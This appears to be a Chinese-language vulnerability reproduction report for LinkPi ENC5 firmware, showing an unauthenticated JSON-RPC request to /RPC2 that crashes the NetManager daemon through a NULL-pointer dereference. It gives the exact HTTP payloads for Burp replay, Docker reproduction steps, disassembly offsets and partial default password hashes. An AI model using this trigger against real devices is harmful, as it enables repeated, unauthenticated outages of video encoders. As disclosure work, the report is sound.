# VULN-jsonrpc-null-deref-dos —— LinkPi ENC5 20260930 nginx `/RPC*` 反代未认证空指针解引用（libLinkBase `JsonRPCServer::call` 未知对象名 → SIGSEGV，vendor RPC daemon 崩溃 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`）
- 发现来源：本轮自审（vendor 公共库 `libLinkBase.so.1.0.0` 的 `JsonRPCServer::call`
  + nginx `web.conf` 的 `/RPC*` 反代规则）
- 漏洞组件：`/usr/lib/libLinkBase.so.1.0.0` 的 `JsonRPCServer::call(QString, QList<QVariant>)`
  （ENC5 偏移 0x2ff30）。该库被 ENC5 的 7 个 vendor RPC daemon 依赖（`objdump -p` 的
  `NEEDED libLinkBase.so.1`：`NetManager`、`PortCtrl`、`Encoder`、`mqtt`、`PTZ`、`OLED`、`Logger`；
  ENC5 无 `/link/bin/Monitor` 二进制）。本轮以 `/link/bin/NetManager` 实测。
- 暴露面：nginx `web.conf` 把 `/RPC*` 无条件反代到各 daemon（无认证、无 header 校验）：
  `/RPC`→6001 Encoder、`/RPC2`→6002 NetManager、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、
  `/RPC5`→7010 PTZ、`/RPC6`→7020（ENC5 无 Monitor 二进制，默认无后端）、`/RPC7`→7030 OLED、
  `/RPC8`→7040 Logger。本轮 PoC 走 `/RPC2` → `127.0.0.1:6002` → `/link/bin/NetManager`
  （Qt JSON-RPC daemon；`net.getState` 正常应答，未知 object 名直接触发 NULL 解引用崩溃）。
- 根因（反汇编，ENC5 `libLinkBase.so.1.0.0`）：
  1. `JsonRPCServer::call` 把 method 拆成 `object.function` 两段；
  2. 0x3013c 用 `QMapData<QString,QObject*>::findNode` 在 `this+0x10` 的 object map
     里查 object 名，0x30140 `cmp r0,#0`，0x3014c `beq 0x308d0`（找不到 object）；
  3. 找不到时走了「插入默认值」分支：0x3096c `QMapDataBase::createNode` 插入该未知 object
     名的新节点，其 value 是 **NULL QObject\***：0x309b8 `movne r3,#0`、0x309bc
     `strne r3,[r5,#0x10]`、0x309c0 `strne r3,[sp,#0x94]`，然后 0x309cc `b 0x30150`；
  4. 0x30150 `ldr r0,[sp,#0x94]`（= NULL）→ 0x30154 `ldr r3,[r0]` → **空指针解引用
     → SIGSEGV**（0x30158 `ldr r3,[r3]` / 0x3015c `blx r3` 都走不到）。
  正常路径在 object 找到时把 `[r0,#0x10]`（QObject*）放进 `[sp,#0x94]`（0x30144/0x30148
  `ldrne`/`strne`），所以只有「object 名未知」才会走到 NULL。function 名未知（object 已知）
  不会崩：只记录 `call func "..." failed` 并返回 `{"result": null}`（对照见 §6）。
- 触发（经 nginx 80 端口、未认证）：
  1. `POST /RPC2` JSON-RPC `{"id":1,"jsonrpc":"2.0","method":"rpcz_<hex>.no_such_method","params":[]}`
  - 任一未登记的 object 前缀（本轮实测 `rpcz_9d858556.no_such_method`）都会使
    `/link/bin/NetManager` 进程立即 `qemu: uncaught target signal 11 (Segmentation fault) - core dumped` 退出。
- 可观察现象（本次实测）：
  - 对照 1：`GET /dashboard.php` → 302 `/login.php`（Web UI 有 `session.php` 会话门）
  - 对照 2：`POST /RPC2` `net.getState` → 200 `{"id":1,"jsonrpc":"2.0","result":{"gw":"eth0",...}}`
    （已知 object、已知 function：daemon 存活）
  - 触发：`POST /RPC2` `rpcz_9d858556.no_such_method` → HTTP **502 Bad Gateway**
  - 复查：再次 `POST /RPC2` `net.getState` → 仍 502（容器内 daemon 已死，不自动恢复）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 302 `/login.php`（nginx/php-fpm 不受影响）
  - 容器日志 `/tmp/netmgr.log` 尾部：`qemu: uncaught target signal 11 (Segmentation fault) - core dumped`
- 证据：`evidence/VULN-jsonrpc-null-deref-dos.pcap`（见 §5）、
  `poc/VULN-jsonrpc-null-deref-dos.py`、本报告
- 估计严重度：CWE-476（NULL Pointer Dereference）→ 未认证远端 daemon 崩溃（DoS），
  CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5**（见 §2 关于重启逻辑的边界说明）

## 2. 前置条件与边界

- 前置条件：
  - **目标 daemon 必须处于运行状态**。真实固件启动链：
    `/link/shell/init.sh` 第 14 行 `/link/bin/Logger &`、第 16 行 `/link/bin/NetManager &`，
    第 20 行 `/link/shell/app.sh start &`；`app.sh` 的 `default_programs` 包含
    `/link/bin/NetManager`（第 190/208 行），`start_monitor()` 每 `sleep 3` 检查一次并把缺失的
    程序重新拉起。**即出厂设备默认运行 NetManager（`/RPC2` 有后端）。**
  - 本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx，见本报告 §3）没有自动拉起任何 daemon，
    因此**在实验容器内按固件 init.sh 的方式手工启动 NetManager**（不改镜像、不加特权、不发布新端口）：
    ```bash
    docker exec -d linkpi_enc5_20260930 sh -c \
      '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
    ```
    之后 nginx 的 `/RPC2`（80 端口）即把请求反代到 `127.0.0.1:6002`。
- 不需要的条件：无需会话、无需 Digest、无需任何 header/凭据；不需要设备重启。
- 边界（如实记录，影响定级）：
  - **ENC5 与 ENCSH 的 daemon 集合差异（实测复核）**：ENC5 固件**没有** `/link/bin/Monitor`
    二进制（ENCSH 有）；`/link/shell/app.sh` 的 `mk_mon_monitor()` 对 `3531DV100` 返回空串
    （第 33-39 行 `if [ "$chip" != "HI3521DV100" ] && [ "$chip" != "3531DV100" ] && ...`），
    **ENC5 的 `/RPC6`→7020 默认无后端**。因此本条改用 ENC5 上默认运行的 NetManager（`/RPC2`）实测。
  - **重启逻辑**：`/link/bin/NetManager` 在 `app.sh` 的 `default_programs` 里，`start_monitor()`
    在 `sleep 3` 循环中会把它重新拉起。因此在真实设备上单次崩溃后约 3 秒会被拉回；
    攻击者可对 `/RPC2` 重复发送未认证的触发请求，持续造成 daemon 不可用（每次一个请求）。
    本实验容器 `entry.sh` 未运行 `app.sh`，本次实测中 NetManager 崩溃后保持死亡（502 持续），
    **未在真实设备上测自动重启窗口**。
  - 每个链接 `libLinkBase` 的 daemon 都注册 `JsonRPCServer`（`objdump -p` 复核 7 个，见 §1），
    但本轮**只在 ENC5 上实测了 NetManager（/RPC2）**；其余 6 个（Encoder/PortCtrl/mqtt/PTZ/
    OLED/Logger）未逐个做崩溃实测，仅从公共库层面记录为同一根因的受影响面。
  - 该 NULL 解引用是进程级崩溃；不会造成持久化破坏（map 里的 NULL 节点随进程死亡消失），
    也不是 RCE（未发现配合的利用路径）。
  - 未测：真实设备（非容器）上 `start_monitor` 重启窗口的实际可观测性。

## 3. 复现环境

- 固件/镜像（本轮 ENC5 实测环境）：
  - 固件 zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；
    `rootfs.img` sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`
  - 镜像 `linkpi-enc5:20260930`，digest
    `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57365）；
    nginx/1.22.1、PHP/8.0.28
- 本轮改动：**仅实验容器内**启动 vendor `/link/bin/NetManager`（见 §2），镜像未改；
  容器内除 `/tmp/netmgr.log` 外无其它落盘改动。

- ENC5 平台差异（与 ENCSH 20260930 逐文件对比，用于本次迁移核验）：
  - 芯片 **HI3531DV100**（`/link/config/hardware.json`：`fac=enc5`、`model=ENC5`；5 路 HDMI 编码器，
    `board.json` 的 `HDMI-A..HDMI-E` 5 个输入）。`/link/webflex` 全部 PHP（499 个文件）、
    `/link/shell/*` 脚本（23 个中 22 个；仅 `link/shell/init/chip.sh` 因芯片不同）、`/usr/nginx/conf/*`、
    `/usr/php/etc/*`、`usr/nginx/sbin/nginx`、`usr/php/sbin/php-fpm` 与 ENCSH 20260930
    **逐字节一致**（sha256 比对无差异）。
  - 二进制差异：`bin/busybox` 同为 BusyBox v1.20.2 但构建日期不同（ENC5 2017-11-24，ENCSH 2018-05-30）；
    `/link/bin/*` 的 vendor daemon（Encoder/NetManager/Logger/OLED/PortCtrl/avahi-daemon/
    dbus-daemon/mqtt/rtc/sls）与 `usr/lib/libLinkBase.so.1.0.0` 等库是 HI3531DV100 对应构建，
    sha256 与 ENCSH 不同；ENCSH 的 `/link/bin/Monitor` 在 ENC5 **不存在**（`app.sh` 的
    `mk_mon_monitor()` 也对 `3531DV100` 排除自动拉起），`/RPC6`→7020 默认无后端；
    ENC5 另带 `link/bin/PTZ`、`link/bin/dl_sdi_fw`（ENCSH 无）。
  - 文件差集：ENC5 新增 `link/config/audio/*`、`link/config/rpc.json`、`etc/openvpn/*`、
    `root/.ssh/*`、`ko/hi3531d_*.ko`、`ko/extdrv/*` 与 `/link/fac/{enc5,enc9,sdi,dsh,enc2}/*`；
    `/link/config` 下与硬件相关的 `board.json`/`hardware.json`/`gpio.json`/`group.json`/`config.json`/
    `videoBuffer.json`/`fac` 内容不同；`/link/config/passwd.json` 与 ENCSH 相同
    （`admin` md5 `21232f29...`、`superadmin` md5 `8136684e...`）。
  - ENC5 固件：`rootfs-enc5-20260930.zip`（75,119,340 字节，HTTP 200，Last-Modified 2026-10-10），
    zip sha256 `e6e85c9d25b34d9c07a8b958d239101d6195ae8f689abe4ceb257d446d473295`；`rootfs.img`（UBI，92,798,976 字节）sha256 `20f922bac6463bbb7c995a7cec4604d20a1b7d20ede59b808216fae198ea327f`；解包出 UBIFS 卷
    `1423782055/ubifs`（`ubireader_extract_files` + `tools/fix_perms.py` 还 inode 权限：
    dirs=311, files=1998, exec=872, links=1557）。
  - 镜像 `linkpi-enc5:20260930` digest `sha256:168be64ea80de34a8be325c6cf5fa339a5e261faeb1444d6ea456b2c4bee84b3`；`docker run -itdP` 只发布 80/tcp。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5_20260930 linkpi-enc5:20260930
PORT=$(docker port linkpi_enc5_20260930 80/tcp | sed 's/.*://')
# 按固件 init.sh 的方式启动 vendor NetManager（镜像 entry.sh 不启动它）
docker exec -d linkpi_enc5_20260930 sh -c \
  '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --project . --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（每次运行随机 `<unknown object>` 名；5 个请求全部带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `POST /RPC2` `net.getState`（有界重试至 daemon 就绪） | 200 `{"id":1,"jsonrpc":"2.0","result":{"gw":"eth0",...}}` |
| 2 | `GET /dashboard.php` | 302 `/login.php`（对照） |
| 3 | `POST /RPC2` `rpcz_<8hex>.no_such_method` | 502 Bad Gateway（daemon SIGSEGV） |
| 4 | `POST /RPC2` `net.getState` | 502（仍死，不自动恢复） |
| 5 | `GET /dashboard.php` | 302 `/login.php`（web 层不受影响） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：`POST /RPC2` 已注册对象 + 已注册方法（`net.getState`）→ HTTP 200 JSON-RPC result（daemon 存活，分发正常）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b58f65c6e7e0fc41713545be
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`GET /dashboard.php` → 302（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b58f65c6e7e0fc41713545be
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=c5b9df3f6f46d07de46e3d4fa4853a26; path=/
Location: /login.php
```

### 第 3 步：触发：`POST /RPC2` 方法名的对象前缀是未注册对象 → `{<random>.no_such_method}` → 502（`/link/bin/NetManager` 段错误崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b58f65c6e7e0fc41713545be
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_9d858556.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 4 步：验证：再发基线的已知方法（`net.getState`）→ 仍 502（daemon 没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-b58f65c6e7e0fc41713545be
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-b58f65c6e7e0fc41713545be
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=a9c1dd2b3915ac03552177d2032d72bb; path=/
Location: /login.php
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-jsonrpc-null-deref-dos.pcap`
- 帧数：**66**；sha256：`fbff59da3ea833a023790c644f6743232511a2927d9e5d7c598bc6bd14637d13`
- 本次运行 nonce：`RV-b58f65c6e7e0fc41713545be`（`MANIFEST.json` 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **5** 处，证明抓包来自本次 PoC 运行）
- 抓包参数：iface `lo0`，过滤 `tcp port 57365`（宿主发布端口）；时间窗 2026-12-20T02:15:38Z – 2026-12-20T02:15:38Z；状态目录 `~/.cache/vuln-repro-capture/`；`evidence/MAP.tsv` 已登记
- HTTP 请求/响应帧序列（tshark 复核：5 个 HTTP 请求、5 个 HTTP 响应）：
  - 帧 6 `POST /RPC2` → 帧 9 (**200**)
  - 帧 19 `GET /dashboard.php` → 帧 21 (**302**)
  - 帧 32 `POST /RPC2` → 帧 35 (**502**)
  - 帧 46 `POST /RPC2` → 帧 49 (**502**)
  - 帧 59 `GET /dashboard.php` → 帧 61 (**302**)

### 5.2 关键响应（本次抓包）

- 帧 9（stream 0）→ HTTP **200**，body: `{ "id": 1, "jsonrpc": "2.0", "result": { "gw": "eth0", "interface": { "erspan0": { "dev": "erspan0", "dns": "", "gw": "", "ip": "", "ipv6": [ ], "link…`
- 帧 21（stream 1）→ HTTP **302**（空 body）
- 帧 35（stream 2）→ HTTP **502**，body: `<html> <head><title>502 Bad Gateway</title></head> <body> <center><h1>502 Bad Gateway</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 49（stream 3）→ HTTP **502**，body: `<html> <head><title>502 Bad Gateway</title></head> <body> <center><h1>502 Bad Gateway</h1></center> <hr><center>nginx/1.22.1</center> </body> </html>`
- 帧 61（stream 4）→ HTTP **302**（空 body）

### 5.3 判定

- `repro-verify.sh` 动态验证结论：**PASS**（PoC 末行协议行与退出码 0 一致；PCAP 含本次 nonce）。
- PoC 协议行：`REPRO_VERDICT: PASS baseline /RPC2 net.getState -> HTTP 200; POST /RPC2 rpcz_9d858556.no_such_method -> HTTP 502; recheck /RPC2 net.getState -> HTTP 502; /dashboard.php 302 before and after (nginx/php-fpm unaffected)`
- 判定依据与对照见 §1、§6；本次运行 full PoC 输出见抓包对应请求（`关键步骤 HTTP 报文` 节）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | 触发前 `POST /RPC2 net.getState`（未认证） | 200，`result` 对象（daemon 存活） | 200 |
| 对照 2 | 触发前 `GET /dashboard.php` 无会话 | 302 `/login.php` | 302 |
| 触发 | `POST /RPC2` 未知 object 的 method | 502，daemon 崩溃 | 502；`signal 11` |
| 复查 | 再次 `POST /RPC2 net.getState` | 502（不自动恢复） | 502 |
| 对照 3 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

## 7. 本轮其他已测候选（未出条目，如实记录）

- **ENC5 的 `/link/bin` daemon 集合（与 ENCSH 比对）**：链接 `libLinkBase.so.1` 的 7 个 ——
  `Encoder`、`Logger`、`mqtt`、`NetManager`、`OLED`、`PortCtrl`、`PTZ`；ENCSH 的 `/link/bin/Monitor`
  在 ENC5 **不存在**（`/RPC6`→7020 无后端）；ENC5 另带 `PTZ`、`dl_sdi_fw`、`avahi-daemon`、
  `dbus-daemon`、`frpc`、`sls` 等。
- **nginx 80 端口全部 RPC 反代映射**（`web.conf`）：`/RPC`→6001、`/RPC2`→6002、
  `/RPC3`→6003、`/RPC4`→6004、`/RPC5`→7010、`/RPC6`→7020、`/RPC7`→7030、
  `/RPC8`→7040、`/RPC9`→7050（`/RPC9` 无对应 vendor 二进制）；另 `/socket.io`→7857、
  `/logger.io`→7859、`/webrtc`→8081、`/config/`→`/link/config/` 等。
- **其余 6 个 libLinkBase daemon（ENC5 容器内未逐个实测崩溃）**：它们在 ENC5 是 HI3531DV100
  对应构建（sha256 与 ENCSH 不同，`libLinkBase.so.1.0.0` 亦不同但同一 `JsonRPCServer::call`
  缺陷经反汇编复核仍在，见 §1/§8）；本轮只对 NetManager（`/RPC2`）做了完整动态实测，
  其余 6 个只从公共库层面记录为同一根因的受影响面，不单独出条目。
  - `Encoder`（6001，`/RPC`）：需要 HiSilicon MPP 内核驱动（`sys` 节点）；容器内无驱动，起不来。
  - `PortCtrl`（6003，`/RPC3`）：NAT 规则相关逻辑，容器内无 netfilter，未测。
  - `mqtt`（6004，`/RPC4`）：ENCSH 轮容器内一启动即 qemu SIGSEGV，未形成稳定复现。
  - `PTZ`（7010，`/RPC5`）：ONVIF 探测（SSRF 候选），未形成 ≥7.0 影响证据。
  - `OLED`（7030，`/RPC7`）：显示类方法，无 exec/文件写。
  - `Logger`（7040，`/RPC8`）：`VirtualTerminal::redirect` 需 `TIOCCONS`，容器内起不来。
- **websocket**：`/socket.io`（7857）、`/logger.io`（7859）、`/webrtc`（8081）、rtmp 1935 /
  8888 / 8801 / 8802 / 88 后端在容器内均无监听。
- **未启动服务**：`onvif`/`wsdd`、`tailscaled`、`frpc`、`rtty`、`Scriptor` 未起。

## 8. 参考

- 固件 `/usr/lib/libLinkBase.so.1.0.0`（ENC5：`JsonRPCServer::call` 0x2ff30、
  `QMapData<QString,QObject*>::findNode` 调用 0x3013c、未命中分支 0x308d0–0x309cc、
  NULL 解引用 0x30150–0x3015c）
- `/link/bin/NetManager`（ENC5；监听 6002，`Worker::getState`/`Worker::update` 见 strings）
- `/usr/nginx/conf/web.conf`（`location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }`）
- `/link/shell/init.sh` 第 14/16/20 行；`/link/shell/app.sh` 的 `default_programs`（第 190/208 行）、
  `start_monitor()`（236–275 行，`sleep 3` 重启循环）、`mk_mon_monitor()`（33–39 行）
- 本报告 §3（镜像/固件环境）、`REPORT-VULN-netmanager-rpc-cmd-injection.md` §7
